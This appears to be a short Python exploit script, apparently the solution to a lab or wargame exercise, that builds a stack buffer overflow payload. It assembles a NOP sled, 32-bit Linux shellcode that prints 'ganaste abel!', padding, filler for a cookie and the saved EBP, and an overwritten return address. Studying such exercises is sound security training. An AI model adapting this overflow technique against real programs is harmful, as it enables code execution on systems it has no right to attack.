from struct import pack

shellcode = "\xeb\x11\x59\xb0\x04\x31\xdb\x43\x31\xd2\xb2\x0e\xcd\x80\xb0\x01\x4b\xcd\x80\xe8\xea\xff\xff\xff\x67\x61\x6e\x61\x73\x74\x65\x20\x61\x62\x65\x6c\x21\x0b"

ret_addr = 0xbffff5d4

output = "\x90" * 20                            # nops iniciales de buf
output += shellcode                             # shellcode
output += "A" * (80 - 20 - len(shellcode))       # padding hasta fin de buf
output += "BBBB"                                # llenar cookie
output += "CCCC"                                # llenar ebp
output += pack("<I", ret_addr)                  # definir return address

print(output)